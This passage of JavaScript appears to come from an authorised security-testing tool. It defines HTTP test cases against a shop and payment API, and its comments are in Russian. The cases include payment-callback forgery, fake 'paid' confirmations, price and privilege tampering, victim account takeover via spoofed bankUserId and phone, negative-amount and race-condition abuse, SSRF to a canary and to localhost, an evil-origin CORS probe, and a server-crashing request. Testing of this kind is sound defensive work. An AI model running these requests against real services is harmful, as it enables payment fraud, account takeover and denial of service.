        summary: 'Создаём заказ на два латте (3 000 ₸), но в поле amount пишем 1. Смотрим, что сохранил сервер.',
        steps: [
          ...loginA,
          { title: 'Заказ: 2 латте за 1 ₸', method: 'POST', url: path, headers: auth, body: { items, amount: 1 }, extract: [{ var: 'order', regex: '"orderId"\\s*:\\s*(\\d+)' }] },
          { title: 'Посмотреть сохранённый заказ', method: 'GET', url: byId.path.replace(':id', '{{order}}'), headers: auth }
        ],
        checks: [{ step: 3, status: 200, regex: '"amount"\\s*:\\s*"?1(\\.0+)?"?\\s*[,}]', note: 'сервер сохранил сумму 1 ₸' }]
      };
    }
    case 'privilege-tamper': {
      if (!loginA || !byId) return null;
      return {
        summary: 'Обычный (не VIP) клиент создаёт заказ на 10 000 ₸ с isVip: true. Положено 3 % кешбэка (300) — проверяем, не начислят ли 10 % (1000).',
        steps: [
          ...loginA,
          { title: 'Заказ с isVip: true', method: 'POST', url: path, headers: auth, body: { items, amount: 10000, isVip: true }, extract: [{ var: 'order', regex: '"orderId"\\s*:\\s*(\\d+)' }] },
          { title: 'Посмотреть кешбэк', method: 'GET', url: byId.path.replace(':id', '{{order}}'), headers: auth }
        ],
        checks: [{ step: 3, status: 200, regex: '"cashback"\\s*:\\s*1000\\b', note: 'начислен VIP-кешбэк обычному клиенту' }]
      };
    }
    case 'callback-forgery': {
      if (!loginA || !createOrder || !byId) return null;
      return {
        summary: 'Создаём заказ и, не платя, сами отправляем на платёжный колбэк «SUCCESS» — без подписи и без авторизации.',
        steps: [
          ...loginA,
          {
            title: 'Создать заказ на 5 000 ₸',
            method: 'POST',
            url: createOrder.path,
            headers: auth,
            body: { items, amount: 5000 },
            extract: [
              { var: 'order', regex: '"orderId"\\s*:\\s*(\\d+)' },
              { var: 'trade', regex: '"tradeNo"\\s*:\\s*"(\\w+)"' }
            ]
          },
          { title: 'Подделать колбэк «оплачено»', method: 'POST', url: path, body: { tradeNo: '{{trade}}', status: 'SUCCESS' } },
          { title: 'Проверить статус заказа', method: 'GET', url: byId.path.replace(':id', '{{order}}'), headers: auth }
        ],
        checks: [
          { step: 3, status: 200, note: 'колбэк принят без подписи' },
          { step: 4, regex: '"status"\\s*:\\s*"paid"', note: 'заказ стал «оплачен» без оплаты' }
        ]
      };
    }
    case 'identity-trust': {
      if (!byId) return null;
      const bankId = V.bank_user_id || 'unknown-bank-id';
      return {
        summary: `Без СМС и без супераппа отправляем на вход «личность из супераппа» жертвы — bankUserId ${bankId} и телефон ${V.phone} — и её же токеном открываем её заказ №${V.order_id}.`,
        steps: [
          {
            title: 'Вход «через BCC» с чужими bankUserId и телефоном',
            method: 'POST',
            url: path,
            body: { bankUserId: bankId, phoneNumber: V.phone, firstName: 'secgate-{{nonce}}' },
            extract: [{ var: 'vic_token', regex: '"token"\\s*:\\s*"([^"]+)"' }]
          },
          { title: 'Открыть заказ жертвы выданным токеном', method: 'GET', url: byId.path.replace(':id', String(V.order_id)), headers: { authorization: 'Bearer {{vic_token}}' } }
        ],
        checks: [
          { step: 0, status: 200, contains: '"token"', note: 'сервер выдал сессию по присланным полям, не спросив банк' },
          { step: 1, status: 200, regex: `"user_id"\\s*:\\s*${V.user_id}\\b`, note: 'с этой сессией открывается заказ жертвы — это её аккаунт' }
        ]
      };
    }
    case 'payment-trust': {
      if (!loginA || !createOrder || !byId) return null;
      const confirmUrl = path.includes(':id') ? path.replace(':id', '{{order}}') : path;
      return {
        summary: 'Создаём заказ на 5 000 ₸, ничего не платим и сами отправляем серверу «оплачено», как это делает мини-апп после шторки оплаты.',
        steps: [
          ...loginA,
          { title: 'Создать заказ на 5 000 ₸', method: 'POST', url: createOrder.path, headers: auth, body: { items, amount: 5000 }, extract: [{ var: 'order', regex: '"orderId"\\s*:\\s*(\\d+)' }] },
          { title: '«Оплачено» от мини-аппа без оплаты', method: 'POST', url: confirmUrl, headers: auth, body: { paid: true, orderId: '{{order}}' } },
          { title: 'Проверить статус заказа', method: 'GET', url: byId.path.replace(':id', '{{order}}'), headers: auth }
        ],
        checks: [
          { step: 3, status: 200, note: 'сервер принял «оплачено» от клиента' },
          { step: 4, regex: '"status"\\s*:\\s*"paid"', note: 'заказ стал «оплачен», хотя денег не было' }
        ]
      };
    }
    case 'negative-amount': {
      if (!loginA) return null;
      return {
        summary: 'Списываем −100 000 бонусов: проверка «бонусов хватает» проходит, а вычитание отрицательного числа начисляет.',
        steps: [...loginA, { title: 'Списать −100 000', method: 'POST', url: path, headers: auth, body: { points: -100000 } }],
        checks: [{ step: 2, status: 200, regex: '"ok"\\s*:\\s*true', note: 'сервер принял отрицательное списание' }]
      };
    }
    case 'race': {
      if (!loginA) return null;
      return {
        summary: 'Отправляем 10 активаций одного одноразового промокода одновременно. Должна пройти одна.',
        steps: [...loginA, { title: '10 активаций разом', method: 'POST', url: path, headers: auth, body: { code: '{{fixture.promo}}' }, parallel: 10 }],
        checks: [{ step: 2, count_status: { status: 200, min: 2 }, note: 'одноразовый код сработал больше одного раза' }]
      };
    }
    case 'ssrf': {
      const p = 'url';
      return {
        summary: 'Подсовываем серверу адрес-ловушку (её обслуживает scope-прокси) — и адрес внутренней сети, который граница не пропустит.',
        steps: [
          { title: 'Ссылка на ловушку', method: 'GET', url: `${path}?${p}=http%3A%2F%2Fcanary.secgate.lab%2F{{nonce}}` },
          { title: 'Ссылка во внутреннюю сеть', method: 'GET', url: `${path}?${p}=http%3A%2F%2F127.0.0.1%3A8800%2Fapi%2Fhealth` }
        ],
        checks: [
          { step: 0, contains: 'SECGATE-CANARY {{nonce}}', note: 'сервер сходил по нашей ссылке и вернул её содержимое' },
          { step: 1, contains: 'blocked', note: 'попытку уйти во внутреннюю сеть остановил scope-прокси' }
        ]
      };
    }
    case 'cors':
      return {
        summary: 'Preflight-запрос от имени чужого сайта: сервер должен отказать, а он отражает Origin и разрешает credentials.',
        steps: [{ title: 'Preflight с чужого сайта', method: 'OPTIONS', url: path, headers: { origin: 'https://evil-{{nonce}}.example', 'access-control-request-method': 'POST' } }],
        checks: [
          { step: 0, in: 'headers', contains: 'access-control-allow-origin: https://evil-{{nonce}}.example', note: 'чужой Origin разрешён' },
          { step: 0, in: 'headers', contains: 'access-control-allow-credentials: true', note: 'вместе с учётными данными' }
        ]
      };
    case 'error-leak':
      return {
        summary: 'Отправляем сломанный JSON: парсер падает, и общий обработчик ошибок показывает внутренности сервера.',
        steps: [{ title: 'Сломанный JSON в теле', method: 'POST', url: path, headers: { 'content-type': 'application/json' }, body: '{"phone": ' }],
        checks: [{ step: 0, status: 500, regex: '"stack"\\s*:\\s*"[^"]*node_modules', note: 'в ответе стек вызовов с путями сервера' }]
      };
    case 'crash': {
      const send = find(endpoints, /otp\/send|send-?code/i);
      if (!send) return null;
      return {
        summary: 'Подтверждаем код для номера, которого нет в базе: async-обработчик бросает исключение, и весь сервер партнёра падает.',
        steps: [
          { title: 'Код для несуществующего номера', method: 'POST', url: send.path, body: { phone: '7999{{nonce}}' }, extract: [{ var: 'c', regex: '"debugCode"\\s*:\\s*"(\\d+)"' }] },
          { title: 'Подтвердить — сервер падает', method: 'POST', url: path, body: { phone: '7999{{nonce}}', code: '{{c}}' } }
        ],
        checks: [{ step: 1, status: 502, contains: 'upstream-error', note: 'сервер оборвал соединение — процесс цели упал' }]
      };
    }
    default:
      return null;
  }
}
